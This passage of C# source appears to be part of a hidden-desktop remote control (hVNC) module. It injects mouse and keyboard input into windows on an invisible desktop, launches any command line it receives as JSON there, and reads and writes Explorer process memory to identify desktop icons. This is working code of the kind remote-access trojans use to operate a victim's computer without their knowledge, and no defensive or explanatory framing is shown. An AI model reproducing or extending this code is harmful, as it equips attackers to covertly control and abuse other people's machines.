                            HandleMouse(session, json);
                            break;
                        case "key":
                            HandleKeyboard(session, json);
                            break;
                        case "launch":
                            HandleLaunch(session, json);
                            break;
                    }
                }
                catch (Exception) { }
            });
            t.IsBackground = true;
            t.Start();
        }

        // ----------------------------------------------------------------
        //  Mouse injection
        // ----------------------------------------------------------------
        private static void HandleMouse(HvncSession session, string json)
        {
            if (!Native.SetThreadDesktop(session.HDesktop)) return;

            int x = JsonInt(json, "x", 0);
            int y = JsonInt(json, "y", 0);
            string button = JsonField(json, "button") ?? "left";
            string action = JsonField(json, "action") ?? "click";
            int scrollDelta = JsonInt(json, "scroll_delta", 0);
            int sx = JsonInt(json, "sx", 0);
            int sy = JsonInt(json, "sy", 0);

            // Move-only events are lightweight
            if (action == "move")
            {
                IntPtr hwnd = FindWindowAtPoint(session.HDesktop, x, y);
                if (hwnd == IntPtr.Zero) return;
                IntPtr target = DeepestChild(hwnd, x, y);
                var pt = new Native.POINT(x, y);
                Native.ScreenToClient(target, ref pt);
                IntPtr lp = MakeLParam(pt.X, pt.Y);
                IntPtr screenLp = MakeLParam(x, y);
                IntPtr hitTest = Native.SendMessageW(target, Native.WM_NCHITTEST, IntPtr.Zero, screenLp);
                Native.SendMessageW(target, Native.WM_SETCURSOR, target,
                    (IntPtr)(((int)hitTest & 0xFFFF) | ((int)Native.WM_MOUSEMOVE << 16)));
                Native.PostMessageW(target, Native.WM_MOUSEMOVE, IntPtr.Zero, lp);
                return;
            }

            IntPtr topWnd = FindWindowAtPoint(session.HDesktop, x, y);
            if (topWnd == IntPtr.Zero)
            {
                HandleDesktopClick(session, x, y, button, action);
                return;
            }

            bool isMenu = IsMenuWindow(topWnd);
            IntPtr targetWnd = isMenu ? topWnd : DeepestChild(topWnd, x, y);
            IntPtr ancestor = Native.GetAncestor(topWnd, Native.GA_ROOT);
            if (ancestor == IntPtr.Zero) ancestor = topWnd;
            if (Native.IsIconic(ancestor)) return;

            // Thread input attach
            uint targetTid = Native.GetWindowThreadProcessId(targetWnd, IntPtr.Zero);
            uint myTid = Native.GetCurrentThreadId();
            bool attached = targetTid != 0 && targetTid != myTid;
            if (attached) Native.AttachThreadInput(myTid, targetTid, true);

            try
            {
                if (!isMenu)
                {
                    Native.BringWindowToTop(ancestor);
                    Native.SetForegroundWindow(ancestor);
                    Native.SetActiveWindow(ancestor);
                    Native.SetFocus(targetWnd);
                }
                session.LastClickedHwnd = targetWnd;

                var clientPt = new Native.POINT(x, y);
                Native.ScreenToClient(targetWnd, ref clientPt);
                IntPtr lp = MakeLParam(clientPt.X, clientPt.Y);
                IntPtr screenLp = MakeLParam(x, y);

                // Activation preamble
                if (!isMenu)
                {
                    Native.SendMessageW(targetWnd, Native.WM_MOUSEACTIVATE, ancestor,
                        MakeLParam(1, (int)Native.WM_LBUTTONDOWN));
                    IntPtr hitTest = Native.SendMessageW(targetWnd, Native.WM_NCHITTEST, IntPtr.Zero, screenLp);
                    Native.SendMessageW(targetWnd, Native.WM_SETCURSOR, targetWnd,
                        (IntPtr)(((int)hitTest & 0xFFFF) | ((int)Native.WM_MOUSEMOVE << 16)));
                }
                Native.PostMessageW(targetWnd, Native.WM_MOUSEMOVE, IntPtr.Zero, lp);
                Native.Sleep(isMenu ? 100u : 10u);

                // Check for caption button clicks
                if (!isMenu && action == "click" && button == "left")
                {
                    int captionCmd = CaptionCommand(ancestor, x, y, screenLp);
                    if (captionCmd != 0)
                    {
                        Native.PostMessageW(ancestor, Native.WM_SYSCOMMAND, (IntPtr)captionCmd, IntPtr.Zero);
                        session.LastClickedHwnd = IntPtr.Zero;
                        return;
                    }
                }

                // Menu click
                if (isMenu && action == "click" && button == "left")
                {
                    HandleMenuClick(targetWnd, x, y, lp);
                    return;
                }

                switch (action)
                {
                    case "click":
                        if (button == "left")
                        {
                            Native.PostMessageW(targetWnd, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, lp);
                            Native.Sleep(30);
                            Native.PostMessageW(targetWnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                        }
                        else if (button == "right")
                        {
                            if (IsShellViewWindow(targetWnd))
                            {
                                Native.PostMessageW(targetWnd, Native.WM_RBUTTONDOWN, (IntPtr)Native.MK_RBUTTON, lp);
                                Native.Sleep(30);
                                Native.PostMessageW(targetWnd, Native.WM_RBUTTONUP, IntPtr.Zero, lp);
                            }
                            else
                            {
                                Native.PostMessageW(targetWnd, Native.WM_CONTEXTMENU, targetWnd, screenLp);
                            }
                            session.ForcedFullFrames = 3;
                        }
                        else if (button == "middle")
                        {
                            Native.PostMessageW(targetWnd, Native.WM_MBUTTONDOWN, (IntPtr)Native.MK_MBUTTON, lp);
                            Native.Sleep(30);
                            Native.PostMessageW(targetWnd, Native.WM_MBUTTONUP, IntPtr.Zero, lp);
                        }
                        break;

                    case "dblclick":
                        Native.PostMessageW(targetWnd, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, lp);
                        Native.Sleep(20);
                        Native.PostMessageW(targetWnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                        Native.Sleep(20);
                        Native.PostMessageW(targetWnd, Native.WM_LBUTTONDBLCLK, (IntPtr)Native.MK_LBUTTON, lp);
                        Native.Sleep(20);
                        Native.PostMessageW(targetWnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                        break;

                    case "scroll":
                        {
                            int wp = (scrollDelta * Native.WHEEL_DELTA) << 16;
                            Native.PostMessageW(targetWnd, Native.WM_MOUSEWHEEL, (IntPtr)wp, screenLp);
                        }
                        break;

                    case "drag":
                        {
                            int dx = x - sx;
                            int dy = y - sy;
                            Native.RECT wndRc;
                            Native.GetWindowRect(ancestor, out wndRc);
                            Native.SetWindowPos(ancestor, IntPtr.Zero,
                                wndRc.Left + dx, wndRc.Top + dy, 0, 0,
                                Native.SWP_NOSIZE | Native.SWP_NOZORDER | Native.SWP_NOACTIVATE);

                            var startPt = new Native.POINT(sx, sy);
                            Native.ScreenToClient(targetWnd, ref startPt);
                            IntPtr startLp = MakeLParam(startPt.X, startPt.Y);
                            Native.PostMessageW(targetWnd, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, startLp);
                            Native.Sleep(20);
                            const int steps = 5;
                            for (int i = 1; i <= steps; i++)
                            {
                                int mx = sx + (x - sx) * i / steps;
                                int my = sy + (y - sy) * i / steps;
                                var movePt = new Native.POINT(mx, my);
                                Native.ScreenToClient(targetWnd, ref movePt);
                                Native.PostMessageW(targetWnd, Native.WM_MOUSEMOVE,
                                    (IntPtr)Native.MK_LBUTTON, MakeLParam(movePt.X, movePt.Y));
                                Native.Sleep(15);
                            }
                            Native.PostMessageW(targetWnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                        }
                        break;
                }
            }
            finally
            {
                if (attached) Native.AttachThreadInput(myTid, targetTid, false);
            }
        }

        // ----------------------------------------------------------------
        //  Desktop background click handler (icons, right-click, taskbar)
        // ----------------------------------------------------------------
        private static void HandleDesktopClick(HvncSession session, int x, int y, string button, string action)
        {
            int screenH = Native.GetSystemMetrics(Native.SM_CYSCREEN);
            int screenW = Native.GetSystemMetrics(Native.SM_CXSCREEN);

            // Click on taskbar area (bottom 48px) — forward to real taskbar
            if (session.TrayHwnd != IntPtr.Zero)
            {
                Native.RECT trayRect;
                Native.GetWindowRect(session.TrayHwnd, out trayRect);
                int trayH = trayRect.Bottom - trayRect.Top;
                if (y >= screenH - trayH)
                {
                    Native.SetThreadDesktop(session.HOrigDesktop);
                    int trayX = x;
                    int trayY = y - (screenH - trayH);
                    var pt = new Native.POINT(trayX, trayY);
                    IntPtr lp = MakeLParam(pt.X, pt.Y);
                    if (button == "left")
                    {
                        Native.PostMessageW(session.TrayHwnd, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, lp);
                        Thread.Sleep(50);
                        Native.PostMessageW(session.TrayHwnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                    }
                    else if (button == "right")
                    {
                        Native.PostMessageW(session.TrayHwnd, Native.WM_RBUTTONDOWN, (IntPtr)Native.MK_RBUTTON, lp);
                        Thread.Sleep(50);
                        Native.PostMessageW(session.TrayHwnd, Native.WM_RBUTTONUP, IntPtr.Zero, lp);
                    }
                    Native.SetThreadDesktop(session.HDesktop);
                    return;
                }
            }

            // Double-click on desktop icon → find which icon and launch it
            if (action == "dblclick" && session.DesktopListViewHwnd != IntPtr.Zero)
            {
                string iconName = GetDesktopIconAt(session, x, y);
                if (iconName != null)
                {
                    string path = ResolveDesktopIcon(iconName);
                    if (path != null)
                    {
                        var si = new Native.STARTUPINFOW();
                        si.cb = (uint)Marshal.SizeOf(typeof(Native.STARTUPINFOW));
                        si.lpDesktop = session.DesktopName;
                        Native.PROCESS_INFORMATION pi;
                        string cmd = path.EndsWith(".lnk", StringComparison.OrdinalIgnoreCase)
                            ? "cmd.exe /c start \"\" \"" + path + "\"" : path;
                        Native.CreateProcessW(null, cmd, IntPtr.Zero, IntPtr.Zero,
                            false, 0, IntPtr.Zero, null, ref si, out pi);
                        if (pi.hProcess != IntPtr.Zero) Native.CloseHandle(pi.hProcess);
                        if (pi.hThread != IntPtr.Zero) Native.CloseHandle(pi.hThread);
                    }
                    return;
                }
            }

            // Right-click on desktop background → open context menu via SHELLDLL_DefView
            if (button == "right" && session.ShellDefViewHwnd != IntPtr.Zero)
            {
                Native.SetThreadDesktop(session.HOrigDesktop);
                IntPtr lp = MakeLParam(x, y);
                Native.PostMessageW(session.ShellDefViewHwnd, Native.WM_RBUTTONDOWN, (IntPtr)Native.MK_RBUTTON, lp);
                Thread.Sleep(50);
                Native.PostMessageW(session.ShellDefViewHwnd, Native.WM_RBUTTONUP, IntPtr.Zero, lp);
                Native.SetThreadDesktop(session.HDesktop);
                return;
            }

            // Single click on desktop → try to select/deselect icon
            if (button == "left" && session.DesktopListViewHwnd != IntPtr.Zero)
            {
                Native.SetThreadDesktop(session.HOrigDesktop);
                var pt = new Native.POINT(x, y);
                Native.ScreenToClient(session.DesktopListViewHwnd, ref pt);
                IntPtr lp = MakeLParam(pt.X, pt.Y);
                Native.PostMessageW(session.DesktopListViewHwnd, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, lp);
                Thread.Sleep(50);
                Native.PostMessageW(session.DesktopListViewHwnd, Native.WM_LBUTTONUP, IntPtr.Zero, lp);
                Native.SetThreadDesktop(session.HDesktop);
            }
        }

        private static string GetDesktopIconAt(HvncSession session, int clickX, int clickY)
        {
            if (session.DesktopListViewHwnd == IntPtr.Zero) return null;

            Native.SetThreadDesktop(session.HOrigDesktop);
            try
            {
                int count = (int)Native.SendMessageW(session.DesktopListViewHwnd, Native.LVM_GETITEMCOUNT, IntPtr.Zero, IntPtr.Zero);
                if (count <= 0) return null;

                uint explorerPid;
                Native.GetWindowThreadProcessId(session.DesktopListViewHwnd, out explorerPid);
                if (explorerPid == 0) return null;

                IntPtr hProc = Native.OpenProcess(
                    Native.PROCESS_VM_OPERATION | Native.PROCESS_VM_READ | Native.PROCESS_VM_WRITE,
                    false, explorerPid);
                if (hProc == IntPtr.Zero) return null;

                try
                {
                    IntPtr remoteMem = Native.VirtualAllocEx(hProc, IntPtr.Zero, 4096,
                        Native.MEM_COMMIT, Native.PAGE_READWRITE);
                    if (remoteMem == IntPtr.Zero) return null;

                    try
                    {
                        int bestDist = int.MaxValue;
                        int bestIdx = -1;

                        for (int i = 0; i < count; i++)
                        {
                            Native.SendMessageW(session.DesktopListViewHwnd, Native.LVM_GETITEMPOSITION,
                                (IntPtr)i, remoteMem);
                            byte[] ptBuf = new byte[8];
                            int bytesRead;
                            Native.ReadProcessMemory(hProc, remoteMem, ptBuf, 8, out bytesRead);
                            int ix = BitConverter.ToInt32(ptBuf, 0);
                            int iy = BitConverter.ToInt32(ptBuf, 4);
                            int dx = clickX - (ix + 36);
                            int dy = clickY - (iy + 36);
                            int dist = dx * dx + dy * dy;
                            if (dist < bestDist && dist < 2500)
                            {
                                bestDist = dist;
                                bestIdx = i;
                            }
                        }

                        if (bestIdx < 0) return null;

                        byte[] lvItem = new byte[60];
                        IntPtr textBuf = (IntPtr)((long)remoteMem + 256);
                        BitConverter.GetBytes(0x0001).CopyTo(lvItem, 0); // mask = LVIF_TEXT
                        BitConverter.GetBytes(bestIdx).CopyTo(lvItem, 4); // iItem
                        BitConverter.GetBytes(0).CopyTo(lvItem, 8); // iSubItem
                        if (IntPtr.Size == 8)
                        {
                            BitConverter.GetBytes(textBuf.ToInt64()).CopyTo(lvItem, 24); // pszText (64-bit offset)
                            BitConverter.GetBytes(260).CopyTo(lvItem, 32); // cchTextMax
                        }
                        else
                        {
                            BitConverter.GetBytes(textBuf.ToInt32()).CopyTo(lvItem, 20); // pszText (32-bit offset)
                            BitConverter.GetBytes(260).CopyTo(lvItem, 24); // cchTextMax
                        }

                        int written;
                        Native.WriteProcessMemory(hProc, remoteMem, lvItem, (uint)lvItem.Length, out written);
                        Native.SendMessageW(session.DesktopListViewHwnd, Native.LVM_GETITEMW, IntPtr.Zero, remoteMem);

                        byte[] nameBuf = new byte[520];
                        int nameRead;
                        Native.ReadProcessMemory(hProc, textBuf, nameBuf, 520, out nameRead);

                        string name = Encoding.Unicode.GetString(nameBuf);
                        int nullIdx = name.IndexOf('\0');
                        if (nullIdx >= 0) name = name.Substring(0, nullIdx);
                        return name.Length > 0 ? name : null;
                    }
                    finally
                    {
                        Native.VirtualFreeEx(hProc, remoteMem, 0, Native.MEM_RELEASE);
                    }
                }
                finally
                {
                    Native.CloseHandle(hProc);
                }
            }
            finally
            {
                Native.SetThreadDesktop(session.HDesktop);
            }
        }

        private static string ResolveDesktopIcon(string iconName)
        {
            string userDesktop = Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory);
            string publicDesktop = Environment.GetEnvironmentVariable("PUBLIC");
            if (publicDesktop != null) publicDesktop = System.IO.Path.Combine(publicDesktop, "Desktop");

            string[] extensions = { "", ".lnk", ".url", ".exe" };
            string[] folders = publicDesktop != null
                ? new[] { userDesktop, publicDesktop }
                : new[] { userDesktop };

            foreach (string folder in folders)
            {
                foreach (string ext in extensions)
                {
                    string path = System.IO.Path.Combine(folder, iconName + ext);
                    if (System.IO.File.Exists(path)) return path;
                }
                string dirPath = System.IO.Path.Combine(folder, iconName);
                if (System.IO.Directory.Exists(dirPath))
                    return "explorer.exe /e," + dirPath;
            }
            return null;
        }

        // ----------------------------------------------------------------
        //  Keyboard injection
        // ----------------------------------------------------------------
        private static void HandleKeyboard(HvncSession session, string json)
        {
            if (!Native.SetThreadDesktop(session.HDesktop)) return;

            int vkCode = JsonInt(json, "vk_code", 0);
            string action = JsonField(json, "action") ?? "press";
            string uChar = JsonField(json, "char") ?? "";
            int modifiers = JsonInt(json, "modifiers", 0);

            bool hasCtrl = (modifiers & 1) != 0;
            bool hasShift = (modifiers & 2) != 0;
            bool hasAlt = (modifiers & 4) != 0;
            bool hasWin = (modifiers & 8) != 0;

            // Standalone Win key → toggle Start menu
            if (vkCode == 0x5B && modifiers == 0)
            {
                ClickStartButton(session.HDesktop);
                return;
            }

            // Win+key shell shortcuts (no target window needed)
            if (hasWin && !hasCtrl && !hasShift && !hasAlt)
            {
                int vk = uChar.Length > 0 ? (Native.VkKeyScanW(uChar[0]) & 0xFF) : vkCode;
                switch (vk)
                {
                    case 0x45: // Win+E — Explorer
                        LaunchOnDesktop("explorer.exe /e,C:\\", session.DesktopName);
                        session.LastClickedHwnd = IntPtr.Zero;
                        return;
                    case 0x52: // Win+R — Run dialog
                        LaunchOnDesktop("rundll32.exe shell32.dll,#61", session.DesktopName);
                        session.LastClickedHwnd = IntPtr.Zero;
                        return;
                    case 0x44: // Win+D — Minimize all
                        Native.EnumDesktopWindows(session.HDesktop, (hw, lp) =>
                        {
                            if (Native.IsWindowVisible(hw) && !IsDesktopShellWindow(hw))
                                Native.PostMessageW(hw, Native.WM_SYSCOMMAND, (IntPtr)Native.SC_MINIMIZE, IntPtr.Zero);
                            return true;
                        }, IntPtr.Zero);
                        return;
                }
            }

            // Win+Shift+M — restore minimized windows
            if (hasWin && hasShift && !hasCtrl && !hasAlt)
            {
                int vk = uChar.Length > 0 ? (Native.VkKeyScanW(uChar[0]) & 0xFF) : vkCode;
                if (vk == 0x4D)
                {
                    Native.EnumDesktopWindows(session.HDesktop, (hw, lp) =>
                    {
                        if (Native.IsIconic(hw))
                            Native.PostMessageW(hw, Native.WM_SYSCOMMAND, (IntPtr)Native.SC_RESTORE, IntPtr.Zero);
                        return true;
                    }, IntPtr.Zero);
                    return;
                }
            }

            // Find target window
            IntPtr hwnd = session.LastClickedHwnd;
            if (hwnd == IntPtr.Zero || !Native.IsWindow(hwnd) || Native.IsIconic(hwnd))
                hwnd = FindFirstVisibleWindow(session.HDesktop);
            if (hwnd == IntPtr.Zero) return;

            // Resolve the actual caret/focus owner
            IntPtr root = Native.GetAncestor(hwnd, Native.GA_ROOT);
            uint ownerTid = Native.GetWindowThreadProcessId(hwnd, IntPtr.Zero);
            if (ownerTid != 0)
            {
                var gui = new Native.GUITHREADINFO();
                gui.cbSize = (uint)Marshal.SizeOf(typeof(Native.GUITHREADINFO));
                if (Native.GetGUIThreadInfo(ownerTid, ref gui) && gui.hwndFocus != IntPtr.Zero &&
                    Native.IsWindow(gui.hwndFocus) && Native.GetAncestor(gui.hwndFocus, Native.GA_ROOT) == root)
                {
                    hwnd = gui.hwndFocus;
                }
            }

            uint targetTid = Native.GetWindowThreadProcessId(hwnd, IntPtr.Zero);
            uint myTid = Native.GetCurrentThreadId();
            bool attached = targetTid != 0 && targetTid != myTid;
            if (attached) Native.AttachThreadInput(myTid, targetTid, true);

            try
            {
                if (Native.GetFocus() != hwnd)
                {
                    Native.SetForegroundWindow(Native.GetAncestor(hwnd, Native.GA_ROOT));
                    Native.SetFocus(hwnd);
                }
                session.LastClickedHwnd = hwnd;

                int vk = uChar.Length > 0 && modifiers == 0
                    ? (Native.VkKeyScanW(uChar[0]) & 0xFF)
                    : vkCode;

                if (uChar.Length > 0 && modifiers == 0)
                {
                    // Plain characters via WM_CHAR
                    foreach (char ch in uChar)
                        Native.PostMessageW(hwnd, Native.WM_CHAR, (IntPtr)ch, IntPtr.Zero);
                }
                else
                {
                    // Dedicated clipboard/edit messages for Ctrl+key
                    if (hasCtrl && !hasShift && !hasAlt && !hasWin)
                    {
                        switch (vk)
                        {
                            case 0x43: Native.SendMessageW(hwnd, Native.WM_COPY, IntPtr.Zero, IntPtr.Zero); break;
                            case 0x56: Native.SendMessageW(hwnd, Native.WM_PASTE, IntPtr.Zero, IntPtr.Zero); break;
                            case 0x58: Native.SendMessageW(hwnd, Native.WM_CUT, IntPtr.Zero, IntPtr.Zero); break;
                            case 0x5A: Native.SendMessageW(hwnd, Native.WM_UNDO, IntPtr.Zero, IntPtr.Zero); break;
                            case 0x41: Native.SendMessageW(hwnd, Native.EM_SETSEL, IntPtr.Zero, (IntPtr)(-1)); break;
                        }
                    }

                    // SetKeyboardState + PostMessage approach
                    byte[] keyState = new byte[256];
                    Native.GetKeyboardState(keyState);
                    if (hasCtrl) keyState[0x11] = 0x80;
                    if (hasShift) keyState[0x10] = 0x80;
                    if (hasAlt) keyState[0x12] = 0x80;
                    Native.SetKeyboardState(keyState);

                    uint sc = Native.MapVirtualKeyW((uint)vk, 0);
                    IntPtr downLP = (IntPtr)(1 | ((int)sc << 16));
                    IntPtr upLP = (IntPtr)(1 | ((int)sc << 16) | (1 << 30) | unchecked((int)(1u << 31)));

                    if (action == "down" || action == "press")
                        Native.PostMessageW(hwnd, Native.WM_KEYDOWN, (IntPtr)vk, downLP);
                    if (action == "up" || action == "press")
                        Native.PostMessageW(hwnd, Native.WM_KEYUP, (IntPtr)vk, upLP);

                    Native.Sleep(100);

                    if (hasCtrl) keyState[0x11] = 0;
                    if (hasShift) keyState[0x10] = 0;
                    if (hasAlt) keyState[0x12] = 0;
                    Native.SetKeyboardState(keyState);
                }
            }
            finally
            {
                if (attached) Native.AttachThreadInput(myTid, targetTid, false);
            }
        }

        // ----------------------------------------------------------------
        //  Launch a process on the hidden desktop
        // ----------------------------------------------------------------
        private static void HandleLaunch(HvncSession session, string json)
        {
            string cmd = JsonField(json, "cmd");
            if (string.IsNullOrEmpty(cmd)) return;
            LaunchOnDesktop(cmd, session.DesktopName);
        }

        private static bool LaunchOnDesktop(string cmdLine, string desktopName)
        {
            var si = new Native.STARTUPINFOW();
            si.cb = (uint)Marshal.SizeOf(typeof(Native.STARTUPINFOW));
            si.lpDesktop = desktopName;
            Native.PROCESS_INFORMATION pi;
            if (Native.CreateProcessW(null, cmdLine, IntPtr.Zero, IntPtr.Zero,
                false, 0, IntPtr.Zero, null, ref si, out pi))
            {
                Native.CloseHandle(pi.hProcess);
                Native.CloseHandle(pi.hThread);
                return true;
            }
            return false;
        }

        // ----------------------------------------------------------------
        //  Desktop cleanup
        // ----------------------------------------------------------------
        private static void CleanupDesktop(HvncSession session)
        {
            if (session.HDesktop == IntPtr.Zero) return;

            // Collect PIDs of all processes on the desktop
            var pids = new HashSet<uint>();
            Native.EnumDesktopWindows(session.HDesktop, (hw, lp) =>
            {
                uint pid;
                Native.GetWindowThreadProcessId(hw, out pid);
                if (pid != 0) pids.Add(pid);
                return true;
            }, IntPtr.Zero);
            if (session.ExplorerPid != 0) pids.Add(session.ExplorerPid);

            foreach (uint pid in pids)
            {
                IntPtr h = Native.OpenProcess(Native.PROCESS_TERMINATE, false, pid);
                if (h != IntPtr.Zero)
                {
                    Native.TerminateProcess(h, 0);
                    Native.CloseHandle(h);
                }
            }
            Native.CloseDesktop(session.HDesktop);
            session.HDesktop = IntPtr.Zero;
        }

        // ----------------------------------------------------------------
        //  Window helpers
        // ----------------------------------------------------------------
        private static IntPtr FindWindowAtPoint(IntPtr hDesktop, int x, int y)
        {
            IntPtr found = IntPtr.Zero;
            Native.EnumDesktopWindows(hDesktop, (hw, lp) =>
            {
                if (Native.IsWindowVisible(hw) && !Native.IsIconic(hw))
                {
                    Native.RECT rc;
                    Native.GetWindowRect(hw, out rc);
                    if (x >= rc.Left && x < rc.Right && y >= rc.Top && y < rc.Bottom)
                    {
                        found = hw;
                        return false; // stop — first match in Z-order
                    }
                }
                return true;
            }, IntPtr.Zero);
            return found;
        }

        private static IntPtr FindFirstVisibleWindow(IntPtr hDesktop)
        {
            IntPtr found = IntPtr.Zero;
            Native.EnumDesktopWindows(hDesktop, (hw, lp) =>
            {
                if (Native.IsWindowVisible(hw) && !Native.IsIconic(hw))
                {
                    found = hw;
                    return false;
                }
                return true;
            }, IntPtr.Zero);
            return found;
        }

        private static IntPtr DeepestChild(IntPtr hwnd, int x, int y)
        {
            IntPtr target = hwnd;
            for (int i = 0; i < 20; i++)
            {
                var pt = new Native.POINT(x, y);
                Native.ScreenToClient(target, ref pt);
                IntPtr child = Native.ChildWindowFromPointEx(target, pt,
                    Native.CWP_SKIPINVISIBLE | Native.CWP_SKIPDISABLED);
                if (child == IntPtr.Zero || child == target) break;
                target = child;
            }
            return target;
        }

        private static bool IsDesktopShellWindow(IntPtr hwnd)
        {
            var buf = new StringBuilder(32);
            int n = Native.GetClassNameW(hwnd, buf, 32);
            string cn = buf.ToString();
            return cn == "Progman" || cn == "WorkerW";
        }

        private static bool IsMenuWindow(IntPtr hwnd)
        {
            var buf = new StringBuilder(32);
            Native.GetClassNameW(hwnd, buf, 32);
            return buf.ToString() == "#32768";
        }

        private static bool IsShellViewWindow(IntPtr hwnd)
        {
            IntPtr current = hwnd;
            for (int i = 0; i < 12; i++)
            {
                if (current == IntPtr.Zero) break;
                var buf = new StringBuilder(32);
                int n = Native.GetClassNameW(current, buf, 32);
                if (buf.ToString() == "SHELLDLL_DefView") return true;
                current = Native.GetParent(current);
            }
            return false;
        }

        private static void ClickStartButton(IntPtr hDesktop)
        {
            IntPtr tray = IntPtr.Zero;
            Native.EnumDesktopWindows(hDesktop, (hw, lp) =>
            {
                var buf = new StringBuilder(32);
                Native.GetClassNameW(hw, buf, 32);
                if (buf.ToString() == "Shell_TrayWnd")
                {
                    tray = hw;
                    return false;
                }
                return true;
            }, IntPtr.Zero);
            if (tray != IntPtr.Zero)
                Native.PostMessageW(tray, Native.WM_SYSCOMMAND, (IntPtr)Native.SC_TASKLIST, IntPtr.Zero);
        }

        private static void HandleMenuClick(IntPtr target, int x, int y, IntPtr clientLp)
        {
            IntPtr hMenu = Native.SendMessageW(target, Native.MN_GETHMENU, IntPtr.Zero, IntPtr.Zero);
            int itemIdx = -1;
            if (hMenu != IntPtr.Zero)
            {
                int count = Native.GetMenuItemCount(hMenu);
                if (count > 0 && count <= 256)
                {
                    for (int i = 0; i < count; i++)
                    {
                        Native.RECT itemRect;
                        if (Native.GetMenuItemRect(IntPtr.Zero, hMenu, (uint)i, out itemRect) &&
                            x >= itemRect.Left && x < itemRect.Right &&
                            y >= itemRect.Top && y < itemRect.Bottom)
                        {
                            itemIdx = i;
                            break;
                        }
                    }
                }
            }
            if (itemIdx >= 0)
            {
                Native.SendMessageW(target, Native.MN_SELECTITEM, (IntPtr)itemIdx, IntPtr.Zero);
                Native.Sleep(50);
                Native.PostMessageW(target, Native.WM_KEYDOWN, (IntPtr)Native.VK_RETURN, (IntPtr)1);
                Native.PostMessageW(target, Native.WM_KEYUP, (IntPtr)Native.VK_RETURN, IntPtr.Zero);
            }
            else
            {
                Native.PostMessageW(target, Native.WM_LBUTTONDOWN, (IntPtr)Native.MK_LBUTTON, clientLp);
                Native.PostMessageW(target, Native.WM_LBUTTONUP, IntPtr.Zero, clientLp);
            }
        }

        private static int CaptionCommand(IntPtr hwnd, int x, int y, IntPtr screenLp)
        {
            IntPtr hit = Native.SendMessageW(hwnd, Native.WM_NCHITTEST, IntPtr.Zero, screenLp);
            int hitVal = (int)hit;
            switch (hitVal)
            {
                case Native.HT_CLOSE: return Native.SC_CLOSE;
                case Native.HT_MINBUTTON: return Native.SC_MINIMIZE;
                case Native.HT_MAXBUTTON:
                    return Native.IsZoomed(hwnd) ? Native.SC_RESTORE : Native.SC_MAXIMIZE;
            }

            int style = Native.GetWindowLongW(hwnd, Native.GWL_STYLE);
            if ((style & 0x00C80000) != 0x00C80000) return 0; // WS_CAPTION | WS_SYSMENU

            Native.RECT rc;
            if (!Native.GetWindowRect(hwnd, out rc)) return 0;

            int dpi = (int)Native.GetDpiForWindow(hwnd);
            if (dpi < 96) dpi = 96;
            int buttonWidth = Math.Max(46 * dpi / 96, Native.GetSystemMetrics(Native.SM_CXSIZE));
            int buttonHeight = Math.Max(30 * dpi / 96, Native.GetSystemMetrics(Native.SM_CYSIZE));

            if (y < rc.Top || y >= rc.Top + buttonHeight ||
                x < rc.Right - 3 * buttonWidth || x >= rc.Right)
                return 0;

            if (x >= rc.Right - buttonWidth) return Native.SC_CLOSE;
            if (x >= rc.Right - 2 * buttonWidth)
            {
                if ((style & 0x00010000) != 0) // WS_MAXIMIZEBOX
                    return Native.IsZoomed(hwnd) ? Native.SC_RESTORE : Native.SC_MAXIMIZE;
                return 0;
            }
            if ((style & 0x00020000) != 0) return Native.SC_MINIMIZE; // WS_MINIMIZEBOX
            return 0;
        }

        private static IntPtr MakeLParam(int lo, int hi)
        {
            return (IntPtr)((hi << 16) | (lo & 0xFFFF));
        }

        // ----------------------------------------------------------------
        //  Minimal JSON field extraction (no library dependency)
        // ----------------------------------------------------------------
        private static string JsonField(string json, string key)
        {
            string needle = "\"" + key + "\"";
            int idx = json.IndexOf(needle, StringComparison.Ordinal);
            if (idx < 0) return null;
            int colon = json.IndexOf(':', idx + needle.Length);
            if (colon < 0) return null;
            string rest = json.Substring(colon + 1).TrimStart();
            if (rest.Length == 0) return null;
            if (rest[0] == '"')
            {
                int end = rest.IndexOf('"', 1);
                return end > 0 ? rest.Substring(1, end - 1) : null;
            }
            // Non-string value — return raw token
            int tokenEnd = 0;
            while (tokenEnd < rest.Length && rest[tokenEnd] != ',' && rest[tokenEnd] != '}' && rest[tokenEnd] != ' ')
                tokenEnd++;
            return rest.Substring(0, tokenEnd);
        }

        private static int JsonInt(string json, string key, int defaultValue)
        {
            string val = JsonField(json, key);
            if (val == null) return defaultValue;
            int result;
            return int.TryParse(val, out result) ? result : defaultValue;
        }
    }
}
